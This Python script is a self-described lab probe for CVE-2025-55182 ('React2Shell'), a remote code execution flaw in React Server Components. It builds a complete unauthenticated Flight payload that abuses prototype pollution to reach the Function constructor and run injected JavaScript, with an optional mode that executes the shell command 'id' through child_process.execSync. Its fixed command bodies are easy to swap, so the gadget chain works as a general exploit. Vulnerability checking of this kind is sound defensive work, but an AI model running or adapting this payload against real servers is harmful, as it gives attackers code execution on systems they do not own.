#!/usr/bin/env python3
"""React2Shell (CVE-2025-55182) — lab check-only probe.

Answers one question: will this server execute JavaScript that I control, from a
single unauthenticated POST? It does that by sending the published Flight
payload with a *fixed* function body that throws its own result back as the
error digest, so the reply carries the proof.

Two modes:

  arith   (default) the injected body is `7*7` — proves code execution without
          touching the shell, the filesystem or the process table.
  cmd     the injected body runs one fixed command (`id`) through
          child_process.execSync, no user input, no shell metacharacters.
          Provided so a lab machine can show the shell hand-off; it is not a
          general-purpose exploit and takes no command argument on purpose.

No other modes. If you want to run arbitrary commands, write your own tool and
point it at a machine you own.

Usage:
    python3 react2shell_check.py --url http://127.0.0.1:3000/ [--mode cmd]

Exit codes: 0 = executed (vulnerable), 1 = not executed (patched or not RSC),
2 = transport/problem before a verdict.
"""

import argparse
import json
import sys
import urllib.request

BOUNDARY = "----WebKitFormBoundaryx8jO2oVc6SWP3Sad"

# The gadget: a plain object that claims to be a resolved chunk, with
# _formData.get pointed at the Function constructor through a reference chain,
# and _prefix holding the body that Function() will compile.
ARITH_BODY = (
    "throw Object.assign(new Error('NEXT_REDIRECT'), {digest: String(7*7)});"
)
CMD_BODY = (
    "var res=process.mainModule.require('child_process')"
    ".execSync('id',{'timeout':5000}).toString().trim();"
    "throw Object.assign(new Error('NEXT_REDIRECT'), {digest: res});"
)


def build_payload(body: str) -> bytes:
    chunk0 = {
        "then": "$1:__proto__:then",
        "status": "resolved_model",
        "reason": -1,
        "value": json.dumps({"then": "$B1337"}),
        "_response": {
            "_prefix": body,
            "_chunks": "$Q2",
            "_formData": {"get": "$1:constructor:constructor"},
        },
    }
    parts = [
        ("0", json.dumps(chunk0)),
        ("1", '"$@0"'),   # chunk 0 is "then" of chunk 1 -> prototype pollution
        ("2", "[]"),      # an array, so .constructor.constructor is Function
    ]
    out = []
    for name, value in parts:
        out.append(f"--{BOUNDARY}\r\n")
        out.append(f'Content-Disposition: form-data; name="{name}"\r\n\r\n')
        out.append(value + "\r\n")
    out.append(f"--{BOUNDARY}--\r\n")
    return "".join(out).encode()


def post(url: str, payload: bytes) -> tuple[int, bytes]:
    req = urllib.request.Request(
        url,
        data=payload,
        method="POST",
        headers={
            "Content-Type": f"multipart/form-data; boundary={BOUNDARY}",
            "Next-Action": "e63e4f1c9f0a4b8d9c2e7a1b3d5f7a9c",  # any value
            "User-Agent": "react2shell-lab/1.0 (class range)",
        },
    )
    try:
        with urllib.request.urlopen(req, timeout=20) as resp:
            return resp.status, resp.read()
    except urllib.error.HTTPError as exc:      # 500 is the normal result
        return exc.code, exc.read()


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--url", default="http://127.0.0.1:3000/")
    ap.add_argument("--mode", choices=("arith", "cmd"), default="arith")
    args = ap.parse_args()

    expected = "49" if args.mode == "arith" else "uid="
    body = ARITH_BODY if args.mode == "arith" else CMD_BODY

    status, reply = post(args.url, build_payload(body))
    text = reply.decode("utf-8", "replace")

    print(f"POST {args.url}  mode={args.mode}")
    print(f"HTTP {status}  {len(reply)} bytes")
    first = text.strip().splitlines()[0] if text.strip() else "(empty body)"
    print(f"first line: {first[:200]}")

    hit = expected in text
    if hit:
        print(f"VERDICT: VULNERABLE — injected code ran (found {expected!r} in the reply)")
        return 0
    print(f"VERDICT: not executed — no {expected!r} in the reply")
    return 1


if __name__ == "__main__":
    try:
        sys.exit(main())
    except urllib.error.URLError as exc:
        print(f"transport error: {exc}", file=sys.stderr)
        sys.exit(2)
